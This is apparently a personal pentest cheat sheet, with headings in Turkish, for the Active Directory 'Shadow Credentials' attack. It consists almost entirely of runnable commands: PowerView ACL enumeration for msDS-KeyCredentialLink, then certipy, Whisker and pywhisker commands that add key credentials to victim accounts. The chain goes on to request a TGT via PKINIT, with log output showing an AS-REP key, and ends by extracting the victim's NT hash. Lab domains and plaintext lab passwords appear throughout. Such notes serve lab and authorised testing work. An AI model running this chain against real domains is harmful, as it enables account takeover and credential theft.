# Shadow Credentials
```
msDS-KeyCredentialLink GUID: 5b47d60f-6051-40fb-99e0-ed3a78604e5d

Windows Hello for Business (WHfB)
```

## msDS-KeyCredentialLink Özniteliğini Arama
```powershell
Get-DomainObjectAcl | Where-Object {
     $_.ObjectAceType -eq "5b47d60f-6051-40fb-99e0-ed3a78604e5d" # msDS-KeyCredentialLink GUID değeri
 } | Select-Object @{Name="PrincipalName"; Expression={Convert-SidToName $_.SecurityIdentifier}},
                   @{Name="TargetObject"; Expression={Convert-SidToName $_.ObjectSID}},
                   ActiveDirectoryRights -Unique


Get-DomainObjectAcl  | Where-Object { $_.ObjectAceType -eq "5b47d60f-6051-40fb-99e0-ed3a78604e5d" }
```
## Certipy-ad
```bash
certipy shadow auto -u 'p.agila@fluffy.htb' -p prometheusx-303 -account winrm_svc -dc-ip 10.10.11.69
```

## Whisker.exe
```powershell
Whisker.exe list /target:VictimUser /domain:warzone.oxsium.local /dc:192.168.0.199

Whisker.exe add /target:VictimUser /domain:warzone.oxsium.local /dc:192.168.0.199 /path:C:\Tools\victimuser.pfx /password:Oxsium123!

.\Whisker.exe remove /target:TargetObject /deviceid:<DeviceID_from_add_command>
```

## PyWhisker
```bash
python3 Tools/pywhisker.py -d 'fluffy.htb' -u 'p.agila' -p 'prometheusx-303' --target 'ca_svc' --action add

certipy-ad auth -pfx aGNzFuXw.pfx -password 'rS9MhFmMFxLod6A8tKqG' -username 'ca_svc' -domain 'fluffy.htb' -dc-ip 10.129.18.236
```

## TGT Alma
```bash
python3 /home/sako/Special-Tools/Active-Directory/PKINITtools/gettgtpkinit.py \ 
  -cert-pfx nPMUcQ1y.pfx \
  -pfx-pass aVMJutPy4375LBwJ043F \
  warzone.oxsium.local/VictimUser \
  /tmp/victimuser.ccache \
  -dc-ip 192.168.0.199
```
```text
2026-04-26 18:13:50,613 minikerberos INFO     Loading certificate and key from file
INFO:minikerberos:Loading certificate and key from file
2026-04-26 18:13:50,630 minikerberos INFO     Requesting TGT
INFO:minikerberos:Requesting TGT
2026-04-26 18:13:50,649 minikerberos INFO     AS-REP encryption key (you might need this later):
INFO:minikerberos:AS-REP encryption key (you might need this later):
2026-04-26 18:13:50,649 minikerberos INFO     997edbc69f9e463467fceb6d1f35f5230da896e9b160e82434ea2945d1b1f280 ( KEY )
INFO:minikerberos:997edbc69f9e463467fceb6d1f35f5230da896e9b160e82434ea2945d1b1f280
2026-04-26 18:13:50,652 minikerberos INFO     Saved TGT to file
INFO:minikerberos:Saved TGT to file
```

## CCACHE Olarak Dışa Aktarma
```bash
export KRB5CCNAME=/tmp/victimuser.ccache
klist
```

## NT Hash Alma
```bash
python3 /home/sako/Special-Tools/Active-Directory/PKINITtools/getnthash.py \
  -key 997edbc69f9e463467fceb6d1f35f5230da896e9b160e82434ea2945d1b1f280 \
  warzone.oxsium.local/VictimUser -dc-ip 192.168.0.199
```


